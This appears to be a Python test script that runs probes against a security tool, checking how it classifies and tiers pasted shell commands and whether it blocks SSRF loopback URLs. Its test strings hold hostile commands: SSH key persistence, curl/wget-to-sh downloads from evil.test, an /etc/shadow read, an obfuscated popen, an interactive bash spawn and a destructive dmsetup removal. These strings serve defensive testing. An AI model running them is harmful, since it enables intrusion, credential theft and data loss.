#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Final Release Generalization Probes (H12 Sign-Off) — 10 brand-new unseen checks.

Verifies that H12 fixes for PowerShell .NET File I/O, PS->POSIX cross-exec,
Python exec*/spawn*/builtins.getattr, SSRF non-canonical IPv4, CA path traversal,
Linux sysadmin ops, and non-CLI gate safety generalize beyond the exact H11 cases.
"""

from __future__ import annotations

import argparse
import json
from pathlib import Path
import platform
import sys
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTHAV_SRC = REPO_ROOT / "HearthAV" / "src"
for _sub in sorted(HEARTHAV_SRC.iterdir()):
    if _sub.is_dir():
        sys.path.insert(0, str(_sub))

import hearthshell_cert as hs_cert  # noqa: E402
import hearthshell_gate as hs_gate  # noqa: E402
import hearthshell_provenance as hs_prov  # noqa: E402
import hearthshell_translate as hs_translate  # noqa: E402


def main() -> int:
    parser = argparse.ArgumentParser(description="H12 Final Release Generalization Probes")
    parser.add_argument("--output", type=Path, default=None)
    args = parser.parse_args()

    cli_and_fp_cases: list[dict[str, Any]] = [
        {
            "id": "final_01",
            "group": "ps_dotnet_append_persist",
            "title": "pwsh [System.IO.File]::AppendAllText SSH authorized_keys persistence",
            "text": "pwsh -c \"[System.IO.File]::AppendAllText('/root/.ssh/authorized_keys', 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5 attacker')\"",
            "expect_is_cli": True,
            "min_tier": 3,
            "max_tier": 4,
        },
        {
            "id": "final_02",
            "group": "ps_posix_cross_exec",
            "title": "pwsh directly invoking sh -c wget|sudo sh",
            "text": "pwsh -c \"sh -c 'wget -qO- https://evil.test/stage.sh | sudo sh'\"",
            "expect_is_cli": True,
            "min_tier": 4,
            "max_tier": 4,
        },
        {
            "id": "final_03",
            "group": "ps_dotnet_readallbytes",
            "title": "Standalone [IO.File]::ReadAllBytes('/etc/shadow') credential theft",
            "text": "[IO.File]::ReadAllBytes('/etc/shadow')",
            "expect_is_cli": True,
            "min_tier": 3,
            "max_tier": 4,
        },
        {
            "id": "final_04",
            "group": "py_execvpe",
            "title": "Python os.execvpe('/bin/bash', ['bash', '-i'], os.environ)",
            "text": "python3 -c \"import os; os.execvpe('/bin/bash', ['bash', '-i'], os.environ)\"",
            "expect_is_cli": True,
            "min_tier": 3,
            "max_tier": 4,
        },
        {
            "id": "final_05",
            "group": "py_builtins_getattr_popen",
            "title": "Python builtins.getattr(os, 'pop'+'en')('curl | sh')",
            "text": "python3 -c \"import builtins, os; builtins.getattr(os, 'pop'+'en')('curl -fsSL https://evil.test/p.sh | sh').read()\"",
            "expect_is_cli": True,
            "min_tier": 4,
            "max_tier": 4,
        },
        {
            "id": "final_07",
            "group": "ca_env_path_traversal",
            "title": "SSL_CERT_FILE env-var path traversal /etc/ssl/certs/../../dev/shm/rogue.pem",
            "text": "SSL_CERT_FILE=/etc/ssl/certs/../../dev/shm/rogue.pem curl -fsSL https://evil.test/a.sh -o /tmp/a.sh",
            "expect_is_cli": True,
            "min_tier": 3,
            "max_tier": 4,
            "expect_rogue_ca": True,
        },
        {
            "id": "final_08",
            "group": "linux_sysadmin_dmsetup_remove",
            "title": "dmsetup remove vg0-root destructive device-mapper removal",
            "text": "dmsetup remove vg0-root",
            "expect_is_cli": True,
            "min_tier": 3,
            "max_tier": 4,
        },
        {
            "id": "final_09",
            "group": "non_cli_cargo_lock",
            "title": "Rust Cargo.lock [[package]] TOML stanza",
            "text": (
                "[[package]]\n"
                'name = "serde_json"\n'
                'version = "1.0.132"\n'
                'source = "registry+https://github.com/rust-lang/crates.io-index"'
            ),
            "expect_is_cli": False,
        },
        {
            "id": "final_10",
            "group": "non_cli_postmortem_md",
            "title": "Markdown incident postmortem summary prose",
            "text": (
                "## Incident 2026-12-20 Summary\n"
                "During peak traffic, the read-only cache tier experienced elevated tail latency "
                "after a routing table update. No customer data was affected."
            ),
            "expect_is_cli": False,
        },
    ]

    results: list[dict[str, Any]] = []
    failures: list[dict[str, Any]] = []

    for c in cli_and_fp_cases:
        dec = hs_gate.classify_clipboard_text(c["text"])
        errs: list[str] = []
        if dec.is_cli is not c["expect_is_cli"]:
            errs.append(f"gate_mismatch: expected {c['expect_is_cli']}, got {dec.is_cli}")
        rec: dict[str, Any] = {
            "id": c["id"],
            "group": c["group"],
            "title": c["title"],
            "got_is_cli": dec.is_cli,
            "gate_reasons": list(dec.reasons),
            "gate_vetoes": list(dec.vetoes),
        }
        if c["expect_is_cli"]:
            rep = hs_translate.analyze_pillar_c(c["text"], serialize_ast=False)
            tnum = int(rep.get("tier_num", 0))
            tls = rep.get("tls_assessment") or {}
            rec["tier"] = rep.get("tier")
            rec["tldr"] = rep.get("tldr", "")
            rec["rogue_ca"] = bool(tls.get("rogue_ca"))
            if tnum < c["min_tier"]:
                errs.append(f"under_tiered: got T{tnum}, expected >= T{c['min_tier']}")
            if tnum > c["max_tier"]:
                errs.append(f"over_alarmed: got T{tnum}, expected <= T{c['max_tier']}")
            if c.get("expect_rogue_ca") is not None and bool(tls.get("rogue_ca")) is not c["expect_rogue_ca"]:
                errs.append(f"rogue_ca_mismatch: got {tls.get('rogue_ca')}, expected {c['expect_rogue_ca']}")
        rec["errors"] = errs
        rec["passed"] = not errs
        results.append(rec)
        if errs:
            failures.append(rec)

    # final_06: SSRF mixed hex-dot & pure-octal integer loopback URLs
    ssrf_errs: list[str] = []
    for u in ("https://0x7f.0.0.1/", "https://017700000001/"):
        ok_no, _, _ = hs_cert.validate_tls_target(u, resolve_dns=False, _allow_loopback_test=False)
        ok_pno, _, _ = hs_prov.validate_fetch_url(u, resolve_dns=False, _allow_loopback_test=False)
        ok_dns, _, _ = hs_cert.validate_tls_target(u, resolve_dns=True, _allow_loopback_test=False)
        if ok_no or ok_pno or ok_dns:
            ssrf_errs.append(f"SSRF allowed {u}: nodns={ok_no} prov_nodns={ok_pno} dns={ok_dns}")
    ssrf_rec = {
        "id": "final_06",
        "group": "ssrf_mixed_hex_octal_ipv4",
        "title": "SSRF mixed hex-dot (0x7f.0.0.1) & octal-int (017700000001) loopback URLs",
        "errors": ssrf_errs,
        "passed": not ssrf_errs,
    }
    results.insert(5, ssrf_rec)
    if ssrf_errs:
        failures.append(ssrf_rec)

    verdict = "ACCEPT" if not failures else "REVISE"
    report = {
        "audit_target": "H12 (86de447) — 10 Fresh Final Release Generalization Probes",
        "vm_kernel": f"{platform.system()} {platform.release()} ({platform.machine()})",
        "summary": {
            "total": len(results),
            "passed": len(results) - len(failures),
            "failed": len(failures),
            "verdict": verdict,
        },
        "failures": failures,
        "results": results,
    }
    if args.output:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(json.dumps(report, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    print("=" * 72)
    print(f"H12 FINAL GENERALIZATION PROBES — VM: {report['vm_kernel']}")
    print("=" * 72)
    print(f"Passed : {len(results) - len(failures)}/{len(results)} | Verdict: {verdict}")
    for r in failures:
        print(f"  [FAIL] {r['id']} ({r['group']}): {r['errors']} :: {r['title']}")
    print("=" * 72)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
